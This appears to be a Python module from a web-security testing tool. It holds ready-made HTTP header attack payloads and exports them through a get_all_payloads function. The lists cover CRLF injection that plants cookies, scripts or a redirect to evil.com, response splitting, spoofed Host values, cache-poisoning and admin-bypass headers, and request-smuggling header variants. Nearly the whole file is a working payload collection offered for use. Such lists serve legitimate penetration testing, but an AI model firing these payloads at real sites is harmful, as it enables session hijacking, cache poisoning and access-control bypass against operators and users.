"""Header Injection / CRLF Standard Payloads"""
from typing import List

CRLF: List[str] = [
    "%0d%0aX-Injected: true",
    "%0aX-Injected: true",
    "%0dX-Injected: true",
    "\\r\\nX-Injected: true",
    "%E5%98%8A%E5%98%8DX-Injected: true",  # UTF-8 CRLF
    "%0d%0aSet-Cookie: hacked=true",
    "%0d%0aSet-Cookie: session=malicious",
    "%0d%0a%0d%0a<script>alert(1)</script>",
    "%0d%0aLocation: https://evil.com",
    "%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK",
]

RESPONSE_SPLITTING: List[str] = [
    "%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>Hacked</h1>",
    "\\r\\nHTTP/1.1 200 OK\\r\\n\\r\\n<script>alert(1)</script>",
    "%0d%0aHTTP/1.1 302 Found%0d%0aLocation: https://evil.com",
]

HOST_HEADER: List[str] = [
    "evil.com", "localhost", "127.0.0.1",
    "evil.com:80", "evil.com:443",
    "evil.com:80@trusted.com",
    "trusted.com@evil.com",
    "trusted.com#@evil.com",
    "[::1]", "spoofed.burpcollaborator.net",
]

CACHE_POISONING: List[str] = [
    "X-Forwarded-Host: evil.com",
    "X-Forwarded-Server: evil.com",
    "X-Forwarded-Scheme: https",
    "X-Forwarded-Proto: https",
    "X-Original-URL: /admin",
    "X-Rewrite-URL: /admin",
    "X-Forwarded-For: 127.0.0.1",
    "X-Custom-IP-Authorization: 127.0.0.1",
    "Forwarded: for=127.0.0.1",
]

REQUEST_SMUGGLING: List[str] = [
    "Content-Length: 0\\r\\nTransfer-Encoding: chunked",
    "Transfer-Encoding: chunked\\r\\nContent-Length: 0",
    "Transfer-Encoding: xchunked",
    "Transfer-Encoding : chunked",
    "Transfer-Encoding: chunked\\r\\nTransfer-Encoding: x",
]

def get_all_payloads() -> List[str]:
    return CRLF + RESPONSE_SPLITTING + HOST_HEADER + CACHE_POISONING + REQUEST_SMUGGLING

__all__ = ['CRLF', 'RESPONSE_SPLITTING', 'HOST_HEADER', 'CACHE_POISONING', 'REQUEST_SMUGGLING', 'get_all_payloads']
